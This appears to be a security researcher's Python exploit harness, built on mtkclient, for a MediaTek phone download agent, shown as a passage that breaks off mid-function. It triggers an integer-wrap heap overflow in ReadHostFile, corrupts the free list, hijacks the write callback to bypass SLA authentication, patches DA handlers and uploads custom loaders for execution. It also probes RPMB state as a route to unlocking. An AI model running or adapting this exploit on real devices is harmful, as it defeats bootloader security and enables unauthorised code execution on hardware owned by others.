#!/usr/bin/env python3
"""L1 test: host-controlled length in the DA's ReadHostFile (SET-FLASH-POLICY).

Pre-auth, RAM-only. After the DA stage 2 ("DA XML SLA is enabled") and the
normal `handle_sla` call, this sends CMD:SECURITY-SET-FLASH-POLICY, waits for
the DA's ReadHostFile request, then claims a chosen length in the `OK@<hex>`
ack (the DA parses it into uVar6 with no bound, then does
`calloc(1, uVar6 + 4)` -- 32-bit add). With len >= 0xFFFFFFFC the allocation
wraps to 0..3 bytes while the DA still reads chunks of up to
_DAT_4006caa4 (0x200000) into it.

Flow per run (all read-only; nothing is written to flash):
  1. SET-FLASH-POLICY -> DA sends ReadHostFile (DwnFile) request
  2. host sends OK@<fake len>         (DA: uVar6 = fake len, alloc(uVar6 + 4))
  3. N chunks: host OK@0x0 -> DA OK -> host payload -> DA OK
  4. break: host sends a valid frame whose ack text is "ZZZZ" -> the handler's
     ack parse fails -> it writes ERR and returns 0xc0010001 -> the handler
     frees our buffer (this is where the 0xC chunk makes the free-list writes)
     -> the dispatcher writes CMD:END through the (hijacked) write callback
     -> stub: repair the free list, r7 = 0 (keeps the loop alive), restore the
     callback, tail-call the real write -> CMD:END arrives -> host acks
     -> dispatcher loop continues -> CMD:START -> host acks -> host sends one
     known pre-SLA command (--probe) and logs every frame that comes back.

Note: the ERR frame is written by the handler BEFORE the buffer is freed, so
the first hijacked write call is the dispatcher's CMD:END write.

Run under the mtkclient venv python, unconfined (libusb):
  mtkclient/.venv/bin/python brom_da_test/da_l1_lenwrap_test.py --len 0xFFFFFFFC
Device: fresh preloader (hold Vol+ + Vol-, plug). DA: October (fw304) DA_BR.
"""
import argparse
import hashlib
import os
import re
import struct
import sys
import threading
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
MTK_DIR = os.environ.get("MTKCLIENT_DIR", os.path.join(os.path.dirname(ROOT), "mtkclient"))
DA_OCT = os.path.join(ROOT, "fw304/extra_images/download_agent/DA_BR.bin")
AUTH_OCT = os.path.join(ROOT, "fw304/extra_images/auth_sv5.auth")
L1_LOG = "/tmp/l1.log"
REAL_STDERR = sys.__stderr__

ARGS = None
CONT_STATE = {"done": False}
DA1BOOT = {"booted": False}
DA2_START = 0x69814
DA2_LEN = 0x65314

if MTK_DIR not in sys.path:
    sys.path.insert(0, MTK_DIR)


def _msg(text):
    try:
        with open(L1_LOG, "a") as f:
            f.write(time.strftime("%H:%M:%S ") + text + "\n")
    except Exception:  # noqa: BLE001
        pass
    try:
        print(text, file=REAL_STDERR, flush=True)
    except Exception:  # noqa: BLE001
        pass


def _bval(fn, timeout):
    """Run fn() with timeout; returns (status, value-or-error)."""
    res = {}

    def run():
        try:
            res["v"] = fn()
        except Exception as e:  # noqa: BLE001
            res["e"] = f"{type(e).__name__}: {e}"

    t = threading.Thread(target=run, daemon=True)
    t.start()
    t.join(timeout)
    if t.is_alive():
        return "timeout", None
    if "e" in res:
        return "err", res["e"]
    return "ok", res.get("v")


def _bounded(fn, timeout):
    """Run fn() with a timeout, return a string describing the outcome."""
    res = {}

    def run():
        try:
            res["value"] = fn()
        except Exception as e:  # noqa: BLE001
            res["exc"] = f"{type(e).__name__}: {e}"

    t = threading.Thread(target=run, daemon=True)
    t.start()
    t.join(timeout)
    if t.is_alive():
        return "timed out"
    if "exc" in res:
        return f"raised {res['exc']}"
    return f"returned {res.get('value')!r}"


def second_policy(self):
    """After the bypass stub (patch at 0x40007cf0): run SET-FLASH-POLICY again
    with a normal 0x100 upload.  The patched handler forces the verify result
    to 0 -> FUN_4000170c() registers the 23 post-SLA commands -> CMD:END OK."""
    _msg("[l1] bypass: 2nd SET-FLASH-POLICY (0x100 upload, patched handler)")
    res = self.send_command(
        self.cmd.cmd_security_set_flash_policy(host_offset=0x8000000, length=int(os.environ.get("L1_FP_LEN", "0x100"), 0)))
    _msg(f"[l1] bypass: 2nd reply: {type(res).__name__} {res!r}")
    if type(res).__name__ != "DwnFile":
        _msg("[l1] bypass: no DwnFile; stopping")
        return
    ok = self.upload(res, bytes(0x100))
    _msg(f"[l1] bypass: upload -> {ok}")
    if not ok:
        return
    cmd = self.cmd.cmd_get_da_info(mem_offset=0x8000000, mem_length=0x20000)
    _msg(f"[l1] bypass: post-SLA probe GET-DA-INFO: {cmd}")
    self.xsend(data=cmd)


def instrument(self):
    """Rewrite 48-bit MEM:// addresses in command XML and log every USB
    transfer (length + first bytes) so /tmp/l1.log shows the wire."""
    import re

    if getattr(self, "_l1_instrumented", False):
        return
    self._l1_instrumented = True
    orig_cmd = self.cmd

    class _CmdAddrFix:
        def __init__(self, cmd):
            self._cmd = cmd

        def __getattr__(self, name):
            fn = getattr(self._cmd, name)
            if not callable(fn):
                return fn

            def wrapped(*a, **kw):
                res = fn(*a, **kw)
                if isinstance(res, str):
                    # L1_MEM_KEEP=1: leave the 48-bit host pointers as they are;
                    # L1_MEM_ADDR=0x...: rewrite them to another 32-bit address
                    if not os.environ.get("L1_MEM_KEEP"):
                        addr = os.environ.get("L1_MEM_ADDR", "0x8000000")
                        fixed = re.sub(r"MEM://0x7fe[0-9a-fA-F]+", "MEM://" + addr, res)
                        if fixed != res:
                            _msg(f"[l1] memaddr: {res[:120]!r} -> {fixed[:120]!r}")
                        res = fixed
                return res
            return wrapped

    if ARGS is not None and getattr(ARGS, "handler_patch", False):
        class _CmdCustomFix(_CmdAddrFix):
            def __getattr__(self, name):
                fn = getattr(self._cmd, name)
                if not callable(fn):
                    return fn

                def wrapped(*a, **kw):
                    res = fn(*a, **kw)
                    if isinstance(res, str) and not DA1BOOT["booted"]:
                        res = res.replace(">CMD:CUSTOM<", ">CMD:SET-HOST-INFO<")
                    return res
                return wrapped

        self.cmd = _CmdCustomFix(orig_cmd)
    else:
        self.cmd = _CmdAddrFix(orig_cmd)
    port = self.mtk.port
    orig_ub = port.usbread
    orig_uw = port.usbwrite

    def _ub(resplen=None, maxtimeout=100, w_max_packet_size=None):
        r = orig_ub(resplen, maxtimeout=maxtimeout, w_max_packet_size=w_max_packet_size)
        try:
            _msg(f"[l1] usbread({resplen}) -> {len(r) if r is not None else None} B "
                 f"{bytes(r or b'')[:24].hex()} {bytes(r or b'')[12:800]!r}")
        except Exception:  # noqa: BLE001
            pass
        return r

    def _uw(data, *a, **kw):
        st = CPY3_STATE
        try:
            if st.get("arm"):
                stage = st.get("stage", 0)
                if stage == 0 and len(data) == 12 and int.from_bytes(bytes(data)[8:12], "little") == 4:
                    _msg("[l1] cpy3: dropping the 4 B length frame header")
                    st["stage"] = 1
                    return True
                if stage == 1:
                    st["stage"] = 2
                    _msg("[l1] cpy3: dropping the 4 B length payload")
                    return True
                if stage == 2 and len(data) == 12:
                    st["xlen"] = int.from_bytes(bytes(data)[8:12], "little")
                    st["stage"] = 3
                    _msg(f"[l1] cpy3: xdata header {st['xlen']} B -> re-framing in 0x200 frames")
                    return True
                if stage == 3:
                    payload = bytes(data)
                    magic = struct.pack("<I", 0xFEEEEEEF)

                    def frame(buf):
                        ok = orig_uw(magic + struct.pack("<II", 1, len(buf)))
                        if not ok:
                            _msg(f"[l1] cpy3: frame({len(buf)} B) header write -> False")
                        elif buf:
                            ok = orig_uw(buf)
                            if not ok:
                                _msg(f"[l1] cpy3: frame({len(buf)} B) payload write -> False")
                        return ok

                    if os.environ.get("L1_HOP"):
                        # run 3aq: no-relocation loaders — the hop frame (read by
                        # handler_x to 0x68000000) reads the loop frame to
                        # 0x68010000 and jumps there; the loop reads the chunks
                        # to 0x68000000 until a 0-len frame, then jumps there.
                        hopname = os.environ.get("L1_HOP_FILE") or "xdata_hop.bin"
                        hop = open(os.path.join(ROOT, "brom_da_test", hopname), "rb").read()
                        loopname = os.environ.get("L1_LOOP_FILE") or "xdata_loop.bin"
                        loop = open(os.path.join(ROOT, "brom_da_test", loopname), "rb").read()
                        ok = frame(hop)
                        _msg(f"[l1] cpy3: sent hop frame ({len(hop)} B) -> {ok}")
                        if ok:
                            ok = frame(loop)
                        _msg(f"[l1] cpy3: sent loop frame ({len(loop)} B) -> {ok}")
                    else:
                        lname = "xdata_loader1.bin" if os.environ.get("L1_LOADER1") else "xdata_loader.bin"
                        loader = open(os.path.join(ROOT, "brom_da_test", lname), "rb").read()
                        ok = frame(loader)
                        _msg(f"[l1] cpy3: sent loader frame ({len(loader)} B) -> {ok}")
                    xchunk = int(os.environ.get("L1_XCHUNK", "0x100"), 0)
                    if ok and os.environ.get("L1_XZERO"):
                        ok = frame(b"")
                        _msg(f"[l1] cpy3: 0-len header frame after loader -> {ok}")
                    off = 0
                    limit = int(os.environ.get("L1_LOADER1") or 0) and xchunk
                    while ok and off < len(payload) and (not limit or off < limit):
                        ch = payload[off:off + xchunk]
                        ok = frame(ch)
                        off += len(ch)
                    if not limit:
                        ok = frame(b"") and ok
                    st["arm"] = False
                    st["stage"] = 0
                    _msg(f"[l1] cpy3: xdata re-framed ({off} B in 0x{xchunk:x} chunks"
                         f" + 0-len end frame) -> {ok}")
                    return ok
            if len(data) > 0x1000:
                r = True
                for off in range(0, len(data), 0x1000):
                    piece = data[off:off + 0x1000]
                    r = orig_uw(piece, *a, **kw) and r
                    _msg(f"[l1] usbwrite(piece {len(piece)} @{off}) -> {r}")
                    if not r:
                        break
                _msg(f"[l1] usbwrite({len(data)}) {bytes(data)[:24].hex()} -> {r}")
                return r
            r = orig_uw(data, *a, **kw)
            _msg(f"[l1] usbwrite({len(data)}) {bytes(data)[:24].hex()} -> {r}")
            return r
        except Exception as e:  # noqa: BLE001
            _msg(f"[l1] usbwrite wrapper error: {type(e).__name__}: {e}")
            try:
                return orig_uw(data, *a, **kw)
            except Exception:  # noqa: BLE001
                return False

    port.usbread = _ub
    port.usbwrite = _uw
    self.usbread = _ub
    self.usbwrite = _uw


def probe_cmd(self, label, xml):
    """Send one post-SLA command and drive its reply like mtkclient does."""
    _msg(f"[l1] probe {label}: send {xml[:70]!r}")
    ok = self.send_command(xml, noack=True)
    _msg(f"[l1] probe {label}: send_command -> {ok}")
    if not ok:
        return False
    cmd, res = self.get_command_result()
    _msg(f"[l1] probe {label}: {cmd} {type(res).__name__}")
    if type(res).__name__ == "UpFile":
        data = self.download(res)
        _msg(f"[l1] probe {label}: download -> {len(data) if data is not None else None} B")
        scmd, sres = self.get_command_result()
        _msg(f"[l1] probe {label}: {scmd} {str(sres)[:60]!r}")
        self.ack()
        tcmd, tres = self.get_command_result()
        _msg(f"[l1] probe {label}: {tcmd} {tres}")
        return True
    return False


def patch_sla(args):
    from mtkclient.Library.DA.xmlflash import xml_lib

    xflash_cls = None
    for name in dir(xml_lib):
        obj = getattr(xml_lib, name)
        if isinstance(obj, type) and hasattr(obj, "handle_sla") \
                and hasattr(obj, "upload"):
            xflash_cls = obj
            break
    if xflash_cls is None:
        raise RuntimeError("xml flash class not found")
    orig = xflash_cls.handle_sla
    state = {"done": False}
    fake_len = args.len

    def patched(self, data=b"\x00" * 0x100, display=True, timeout=0.5):
        if state["done"]:
            return orig(self, data=data, display=display, timeout=timeout)
        state["done"] = True
        if not state.get("dbg_wrapped"):
            # USB log channel probe: mtkclient's xread() skips type-2 Message
            # frames and calls self.debug(f"[DA] {priority} {msg}") for each.
            state["dbg_wrapped"] = True
            _od = self.debug

            def _dbg(msg, *a, **k):
                try:
                    s = str(msg)
                    if "[DA]" in s:
                        _msg(f"[l1] da: {s[:300]}")
                except Exception:  # noqa: BLE001
                    pass
                return _od(msg, *a, **k)

            self.debug = _dbg
        try:
            _msg(f"[l1] SET-FLASH-POLICY (len arg 0x100); fake ack len={hex(fake_len)}")
            result = self.send_command(
                self.cmd.cmd_security_set_flash_policy(host_offset=0x8000000, length=int(os.environ.get("L1_FP_LEN", "0x100"), 0)))
            _msg(f"[l1] reply: {type(result).__name__} {result!r}")
            if type(result).__name__ != "DwnFile":
                _msg("[l1] no DwnFile (ReadHostFile request); stopping")
                raise SystemExit(0)
            _msg(f"[l1] ReadHostFile: source_file={getattr(result, 'source_file', None)!r} "
                 f"packet_length={getattr(result, 'packet_length', None)!r}")

            self.ack_value(fake_len)
            resp = self.get_response()
            _msg(f"[l1] after OK@{hex(fake_len)}: DA said {resp!r}")
            if "OK" not in resp:
                _msg("[l1] no OK after ack; stopping")
                raise SystemExit(0)

            if args.chunk_file:
                payload = open(args.chunk_file, "rb").read()[:args.chunk]
                if len(payload) < args.chunk:
                    payload += bytes([args.fill]) * (args.chunk - len(payload))
                _msg(f"[l1] payload from {args.chunk_file} ({len(payload)} B)")
            else:
                payload = bytes([args.fill]) * args.chunk
            for i in range(args.chunks):
                self.ack_value(0)
                _msg(f"[l1] chunk {i}: pre-ack -> {_bounded(self.get_response, 5.0)}")
                self.xsend(data=payload)
                _msg(f"[l1] chunk {i}: sent {len(payload)} B; DA -> "
                     f"{_bounded(self.get_response, 5.0)}")
                time.sleep(0.05)

            if args.hijack:
                # valid framing (two writes), valid magic, but the ack text is not
                # "OK..." -> the small-ack parse fails -> "Host notice error or user
                # cancel" error path (no leftover bytes in the stream).
                hdr = struct.pack("<III", 0xFEEEEEEF, 1, 4)
                try:
                    self.usbwrite(hdr)
                    self.usbwrite(b"ZZZZ")
                    _msg("[l1] hijack: sent valid frame with 'ZZZZ' ack text (error path)")
                except Exception as e:  # noqa: BLE001
                    _msg(f"[l1] hijack: frame write raised {e!r}")
                sent_probe = False
                for i in range(24):
                    st, v = _bval(self.get_response, 5.0)
                    sv = str(v)
                    _msg(f"[l1] hijack read {i}: {st} {sv[:220]!r}")
                    if st != "ok":
                        continue
                    if args.ack_err and sv.strip() == "ERR":
                        # register-mode stub: CMD:END is never sent; the
                        # dispatcher reads its ack straight after the free
                        try:
                            self.ack()
                            _msg("[l1] hijack: acked ERR (no CMD:END frame in this variant)")
                        except Exception as e:  # noqa: BLE001
                            _msg(f"[l1] hijack: ERR ack failed {e!r}")
                        continue
                    if "CMD:END" in sv:
                        try:
                            self.ack()
                            _msg("[l1] hijack: acked CMD:END")
                        except Exception as e:  # noqa: BLE001
                            _msg(f"[l1] hijack: ack failed {e!r}")
                    elif "CMD:PROGRESS-REPORT" in sv:
                        # the handler reports progress; mtkclient acks each one
                        # (xml_lib get_command_result: CMD:PROGRESS-REPORT -> ack,
                        # repeat until "OK!EOT")
                        try:
                            self.ack()
                            _msg("[l1] hijack: acked CMD:PROGRESS-REPORT")
                        except Exception as e:  # noqa: BLE001
                            _msg(f"[l1] hijack: progress ack failed {e!r}")
                    elif "OK!EOT" in sv:
                        # NOTIFY-INIT-HW ends with write("OK!EOT", 7) + read(ack)
                        try:
                            self.ack()
                            _msg("[l1] hijack: acked OK!EOT")
                        except Exception as e:  # noqa: BLE001
                            _msg(f"[l1] hijack: OK!EOT ack failed {e!r}")
                    elif "CMD:START" in sv and not sent_probe:
                        sent_probe = True
                        try:
                            # mtkclient acks CMD:START first (xml_lib: self.ack()),
                            # then the next command frame follows
                            self.ack()
                            _msg("[l1] hijack: acked CMD:START")
                            if args.cont:
                                # hand over to mtkclient: the register stub
                                # already called FUN_4000170c, the dispatcher
                                # loop is alive and now reads the next command.
                                # mtkclient's stock cmd_* defaults carry 48-bit
                                # "host memory" addresses (MEM://0x7fe8...); the
                                # DA answers OK to GET-HW-INFO but never sends
                                # the UPLOAD-FILE for it (02:27 and 02:45 runs),
                                # while MEM://0x8000000:0x100000 worked (02:37).
                                # Rewrite those addresses on the way out.
                                time.sleep(0.05)
                                instrument(self)
                                if os.environ.get("L1_DA_LOG"):
                                    # the log level of mtkclient's setup_env only
                                    # reaches DA stage 1: the 2nd DA boots with
                                    # its own defaults -> set it on DA2 here so
                                    # its debug logs arrive as DT_MESSAGE frames
                                    lvl = os.environ.get("L1_DA_LOG", "1")
                                    name = {"0": "TRACE", "1": "DEBUG", "2": "INFO",
                                            "3": "WARN", "4": "ERROR"}.get(lvl, "DEBUG")
                                    try:
                                        r = self.send_command(
                                            self.cmd.cmd_set_runtime_parameter(
                                                da_log_level=name, log_channel="BOTH"))
                                        _msg(f"[l1] DA2 runtime log: {name}/BOTH -> {r!r}")
                                    except Exception as e:  # noqa: BLE001
                                        _msg(f"[l1] DA2 runtime log failed: {e!r}")
                                # the DA answers the first GET-HW-INFO completely
                                # (02:57 run) and then never answers a second one;
                                # keep the one successful call and let reinit reuse it
                                _orig_gw = self.get_hw_info
                                _hw_state = {"done": False}

                                def _gw_once(*a, **kw):
                                    if getattr(args, "skip_hw", False):
                                        # GET-HW-INFO (handler FUN_40006f7c) leaves the
                                        # DA dead (03:17 run): skip it so the flow reaches
                                        # check_lifecycle / printgpt, and fill daconfig
                                        # with the values from the captured hw-info XML
                                        # (03:28 run: UFS, block 0x1000, lu0/lu1 0x400000,
                                        # lu2 0x3b96000000, lu3 0)
                                        _msg("[l1] get_hw_info: skipped (--skip-hw); "
                                             "daconfig.storage filled from the 03:28 hw-info")
                                        try:
                                            st = self.daconfig.storage
                                            st.storagetype = "UFS"
                                            st.flashtype = "ufs"
                                            st.ufs.block_size = 0x1000
                                            self.config.pagesize = 0x1000
                                            self.daconfig.pagesize = 0x1000
                                            st.ufs.lu0_size = 0x400000
                                            st.ufs.lu1_size = 0x400000
                                            st.ufs.lu2_size = 0x3B96000000
                                            st.ufs.lu3_size = 0
                                            st.ufs.cid = "484E385431363245484B58303431000000000000"
                                            st.set_flash_size()
                                            _msg(f"[l1] storage: flashtype={st.flashtype} "
                                                 f"flashsize={hex(st.flashsize) if st.flashsize else None} "
                                                 f"pagesize={hex(self.config.pagesize)}")
                                        except Exception as e:  # noqa: BLE001
                                            _msg(f"[l1] storage fill failed: {e!r}")
                                        return True
                                    if _hw_state["done"]:
                                        _msg("[l1] get_hw_info: cached (second call skipped)")
                                        return True
                                    _hw_state["done"] = True
                                    r = _orig_gw(*a, **kw)
                                    _msg(f"[l1] get_hw_info -> {r}")
                                    return r

                                self.get_hw_info = _gw_once
                                CONT_STATE["done"] = True
                                _msg("[l1] continue: handle_sla -> True, mtkclient takes over")
                                return True
                            if args.emmc_fn:
                                # stock CMD:EMMC-CONTROL <function> via probe_cmd (e.g.
                                # GET-RPMB-STATUS: tests whether the RPMB auth key is
                                # provisioned — the fail-open condition for unlock)
                                instrument(self)
                                time.sleep(0.05)
                                try:
                                    xml = self.cmd.cmd_emmc_control(
                                        function=args.emmc_fn, mem_offset=0x8000000,
                                        mem_length=0x20000)
                                    probe_cmd(self, f"emmc-{args.emmc_fn}", xml)
                                except Exception as e:  # noqa: BLE001
                                    _msg(f"[l1] emmc-{args.emmc_fn} failed {e!r}")
                                raise SystemExit(0)
                            if args.seq:
                                # reproduce the GET-HW-INFO death harness-side:
                                # GET-HW-INFO (upload driven to completion) then
                                # GET-DA-INFO; the 2nd reply shows whether the
                                # handler leaves the DA dead
                                instrument(self)
                                time.sleep(0.05)
                                seq = [
                                    ("hw-info", lambda: self.cmd.cmd_get_hw_info(
                                        host_mem_offset=0x8000000, length=0x100000)),
                                    ("da-info", lambda: self.cmd.cmd_get_da_info(
                                        mem_offset=0x8000000, mem_length=0x20000)),
                                ]
                                for label, fn in seq:
                                    try:
                                        ok = probe_cmd(self, label, fn())
                                        _msg(f"[l1] seq {label}: ok={ok}")
                                    except Exception as e:  # noqa: BLE001
                                        _msg(f"[l1] seq {label} failed {e!r}")
                                        ok = False
                                    if not ok:
                                        break
                                raise SystemExit(0)
                            if args.multi:
                                # N post-SLA commands in a row (no handover):
                                # 2nd run of the same command tells whether the
                                # "one command then dead" is generic or tied to
                                # the GET-HW-INFO handler
                                instrument(self)
                                time.sleep(0.05)
                                for i in range(args.multi):
                                    xml = self.cmd.cmd_get_da_info(
                                        mem_offset=0x8000000, mem_length=0x20000)
                                    try:
                                        probe_cmd(self, f"da-info#{i + 1}", xml)
                                    except Exception as e:  # noqa: BLE001
                                        _msg(f"[l1] probe da-info#{i + 1} failed {e!r}")
                                        break
                                raise SystemExit(0)
                            time.sleep(0.05)
                            if args.bypass:
                                second_policy(self)
                            else:
                                if args.probe == "notify":
                                    # pre-SLA CMD:NOTIFY-INIT-HW, no host file, no big alloc
                                    cmd = self.cmd.cmd_notify_init_hw()
                                elif args.probe == "hw-info":
                                    cmd = self.cmd.cmd_get_hw_info(
                                        host_mem_offset=0x8000000, length=0x100000)
                                elif args.probe == "dev-info":
                                    # pre-SLA CMD:SECURITY-GET-DEV-FW-INFO (+0x800 alloc)
                                    cmd = self.cmd.cmd_get_dev_info(
                                        host_mem_offset=0x8000000, length=0x100000)
                                else:
                                    cmd = self.cmd.cmd_get_da_info(
                                        mem_offset=0x8000000, mem_length=0x20000)
                                _msg(f"[l1] hijack: sending probe {args.probe}: {cmd}")
                                self.xsend(data=cmd)
                        except Exception as e:  # noqa: BLE001
                            _msg(f"[l1] hijack: cmd send failed {e!r}")
                _msg("[l1] hijack: read loop done")
                raise SystemExit(0)
            # default: stop right after the chunk loop (no bad header --
            # a garbage envelope leaves the DA silent, see 21:42 run)
            if args.bad_header:
                bad = struct.pack("<III", 0xDEADBEEF, 1, 4) + b"XXXX"
                try:
                    self.usbwrite(bad)
                    _msg("[l1] sent bad header")
                except Exception as e:  # noqa: BLE001
                    _msg(f"[l1] bad header write raised {type(e).__name__}: {e}")
                for i in range(4):
                    _msg(f"[l1] drain {i}: {_bounded(self.get_response, 6.0)}")
            else:
                for i in range(2):
                    _msg(f"[l1] post-loop drain {i}: {_bounded(self.get_response, 3.0)}")
        except SystemExit:
            raise
        except Exception as e:  # noqa: BLE001
            _msg(f"[l1] exception: {type(e).__name__}: {e}")
        _msg("[l1] done (stopping cleanly)")
        raise SystemExit(0)

    xflash_cls.handle_sla = patched

    if args.da_patch or args.patch_da2_only:
        # patch_da() (DA2 hash binding + CMD:CUSTOM) only runs in upload_da1 when
        # daloader.patch is already True; the preloader path resets it to False
        # right before upload_da, so force it here.
        orig_upload_da = xflash_cls.upload_da

        def patched_upload_da(self, *a, **kw):
            self.mtk.daloader.patch = True
            _msg("[l1] da_patch: daloader.patch = True (patch_da at upload)")
            return orig_upload_da(self, *a, **kw)

        xflash_cls.upload_da = patched_upload_da

    if args.patch_da2_only:
        # the preloader verifies DA1's own RSA signature (DAA): touching DA1's
        # DA2 hash field gives DAA_SIG_VERIFY_FAILED (0x7024).  Keep DA1 stock
        # and patch only DA2, to test whether DA1 checks DA2's hash at BOOT-TO.
        def patched_patch_da(self, da1, da2):
            _msg("[l1] patch_da2_only: DA1 kept stock (DAA), patching DA2 only")
            pda2 = self.xmlft.patch_da2(da2)
            if pda2 is None or len(pda2) != len(da2):
                _msg("[l1] patch_da2_only: patch_da2 failed, using stock DA2")
                pda2 = da2
            self.mtk.daloader.patch = True
            siglen = self.daconfig.da_loader.region[2].m_sig_len
            self.daconfig.da2 = pda2[:-siglen]
            _msg(f"[l1] patch_da2_only: DA2 patched ({len(pda2)} B, sig {hex(siglen)})")
            return da1, pda2

        xflash_cls.patch_da = patched_patch_da

    # `mtk.py da rpmb r --sector/--sectors` passes str/None down to read_rpmb
    from mtkclient.Library.DA.xmlflash.extension import v6 as v6mod
    orig_read_rpmb = v6mod.XmlFlashExt.read_rpmb

    def read_rpmb_ints(self, filename=None, sector=None, sectors=None, display=True):
        _msg(f"[l1] read_rpmb: sector={sector!r} sectors={sectors!r}")
        sector = int(sector) if sector is not None else 0
        sectors = int(sectors) if sectors is not None else 0
        return orig_read_rpmb(self, filename=filename, sector=sector, sectors=sectors,
                              display=display)

    v6mod.XmlFlashExt.read_rpmb = read_rpmb_ints

    if os.environ.get("L1_PROBE"):
        # read-only probe after the DA XML extension is loaded (see _probe_run)
        orig_css = v6mod.XmlFlashExt.custom_set_storage
        probe_state = {"done": False}

        def probe_css(self, ufs=False):
            r = orig_css(self, ufs=ufs)
            _msg(f"[l1] probe: custom_set_storage(ufs={ufs}) -> {r}")
            if not probe_state["done"]:
                probe_state["done"] = True
                try:
                    _probe_run(self)
                except Exception as e:  # noqa: BLE001
                    _msg(f"[l1] probe failed: {type(e).__name__}: {e}")
            return r

        v6mod.XmlFlashExt.custom_set_storage = probe_css
        _msg("[l1] probe: hook armed (after DA XML extension load)")

    if args.handler_patch:
        # round 2: after the register stub (and mtkclient takes over), patch the
        # top-level SET-HOST-INFO handler body from the host; the harness then
        # rewrites patch()'s outgoing CMD:CUSTOM to CMD:SET-HOST-INFO (the name
        # the stock, unmodified DA has registered)
        global PATCHFIX, PATCHFIX3
        PATCHFIX = any(k in args.handler_file for k in ("patchfix", "patchctl", "patchrd", "patchcpy"))
        global PATCHRAW
        PATCHRAW = "patchrd2" in args.handler_file or "patchrd3" in args.handler_file
        PATCHFIX3 = any(k in args.handler_file for k in ("patchfix3", "patchfix4", "patchfix5", "patchfix6", "patchrd"))
        global PATCHCTL
        PATCHCTL = any(k in args.handler_file for k in ("patchctl", "patchcpy"))
        payload2 = open(os.path.join(ROOT, args.handler_file), "rb").read()
        handler_code = bytes.fromhex(args.handler_hex)
        assert len(handler_code) == 0x48, len(handler_code)
        orig_patch = v6mod.XmlFlashExt.patch
        r2state = {"done": False}

        def patched_patch(self):
            if not r2state["done"] and CONT_STATE["done"]:
                r2state["done"] = True
                try:
                    round2_handler_patch(self.xflash, payload2, handler_code, args.len, args)
                except Exception as e:  # noqa: BLE001
                    _msg(f"[l1] round2 failed: {type(e).__name__}: {e}")
            xd = orig_patch(self)
            if os.environ.get("L1_FIXRPMB") and xd is not None:
                xd = _fix_xml_ufs_desc(xd)
            tsz = int(os.environ.get("L1_XDATA_TINY") or 0)
            if tsz and xd is not None:
                tiny = bytes.fromhex("0000a0e31eff2fe1") * 4  # mov r0,#0 ; bx lr x4
                out = tiny + b"\x00" * max(0, tsz - len(tiny))
                _msg(f"[l1] xdata tiny: {len(xd)} B -> {len(out)} B")
                return out
            return xd

        v6mod.XmlFlashExt.patch = patched_patch


PATCHFIX = False
PATCHFIX3 = False
PATCHCTL = False
PATCHRAW = False
CPY3_STATE = {}


def _round2_fix(xml, handler_code):
    """Round-2 pacing for the patchfix/patchfix2/patchfix3 stubs.

    patchfix/patchfix2 ([sb+4] stays = C): every write callback call
    re-enters the stub and does one framed [sb] read.  Paced: listen for DA
    frames; whenever the DA is silent (blocked on a read) feed the next item
    of the script [frame, frame, OK, frame, OK, ...].

    patchfix3 (single shot: the stub restores [sb+4] = REAL_WRITE, does an
    ICIALLU and sets r7 = 0): the expected host view is
      DA writes ERR (no ack: it is not a request)  ->  stub read: frame
      dispatcher reply read (max 0x40): OK         ->  loop flag stays 1
      dispatcher loop top: writes CMD:START        ->  host acks it
      dispatcher reply read: the same OK ack       ->  reads the next command
    so the script is [frame, OK] and the loop then waits for CMD:START."""
    def send_frame():
        xml.usbwrite(struct.pack("<III", 0xFEEEEEEF, 1, len(handler_code)))
        xml.usbwrite(handler_code)

    if PATCHCTL:
        # End the download loop with a non-"OK" text frame: the engine logs and
        # writes 4 B "ERR" (through the hijacked write callback = our stub),
        # returns 0xc0010001, the handler returns it, the dispatcher formats
        # CMD:END (result ERR) and writes it - that write is the stub again:
        # it writes through REAL_WRITE, decodes the handler body and sets
        # r7 = 0, so the loop flag check (`uVar4 != 0xc0010003 && uVar4 != 0`)
        # sees 0 and the loop stays 1 -> CMD:START.
        # Then answer every frame in order (ERR: no ack, CMD:END: OK ack,
        # CMD:START: OK ack) until CMD:START is acked.
        xml.usbwrite(struct.pack("<III", 0xFEEEEEEF, 1, 4))
        xml.usbwrite(b"ZZZZ")
        _msg("[l1] round2[ctl]: sent ZZZZ text frame (engine error path)")
        for i in range(8):
            st, v = _bval(xml.get_response, 20.0)
            if st != "ok":
                _msg(f"[l1] round2[ctl] read {i}: {st} {v}")
                break
            sv = str(v)
            _msg(f"[l1] round2[ctl] read {i}: {sv[:200]!r}")
            if sv.strip() == "ERR":
                # the 4 B ERR is the engine's error write; the CMD:END write
                # that follows is swallowed by the hijacked callback (the stub
                # drops it and returns to 0x4000a688), so the dispatcher's
                # reply read (max 0x40) is the first host->DA read after it:
                # ack the ERR (like the round-1 hijack) so that read gets OK.
                xml.ack()
                _msg("[l1] round2[ctl]: engine ERR frame -> acked (reply read max 0x40)")
                continue
            if "CMD:START" in sv:
                xml.ack()
                _msg("[l1] round2[ctl]: acked CMD:START -> done")
                break
            if "CMD:END" in sv:
                xml.ack()
                _msg("[l1] round2[ctl]: acked CMD:END (OK reply)")
                continue
            _msg(f"[l1] round2[ctl]: frame {sv[:80]!r} (no ack)")
        if any(k in getattr(ARGS, "handler_file", "") for k in ("patchcpy3", "patchcpy4", "patchcpy5", "patchcpy6", "patchcpy7", "patchcpy9", "patchcpy10", "patchcpy11")):
            CPY3_STATE.update({"arm": True, "stage": 0})
            _msg("[l1] cpy3: armed the 4 B length frame drop")
        return True

    if PATCHFIX3:
        # fast path: NO idle waits.  Runs 5/6/7 (patchfix3/4/5) all went silent
        # with the 2 s pacing: the stub read and the dispatcher reply read got
        # their frames 2 s late -> if the DA's read gives up earlier both reads
        # fail -> the dispatcher takes the error path (0x4000a8dc) and returns.
        # The stub read is the first read after the CMD:END write, the reply
        # read (max 0x40) the next one, so FIFO order is frame then OK.
        if PATCHRAW:
            # the stub reads the bare 72 B handler body with the raw USB read
            xml.usbwrite(handler_code)
            _msg("[l1] round2[fix]: sent raw 72 B handler body (fast, no header)")
        else:
            send_frame()
            _msg("[l1] round2[fix]: sent handler frame (fast, no idle wait)")
        xml.ack()
        _msg("[l1] round2[fix]: sent OK reply (fast, no idle wait)")
        for i in range(30):
            st, v = _bval(xml.get_response, 2.0)
            if st == "err":
                _msg(f"[l1] round2[fix] read {i}: err {v}")
                continue
            if st != "ok":
                continue
            sv = str(v)
            _msg(f"[l1] round2[fix] read {i}: {sv[:200]!r}")
            if "CMD:START" in sv:
                xml.ack()
                _msg("[l1] round2[fix]: acked CMD:START -> done")
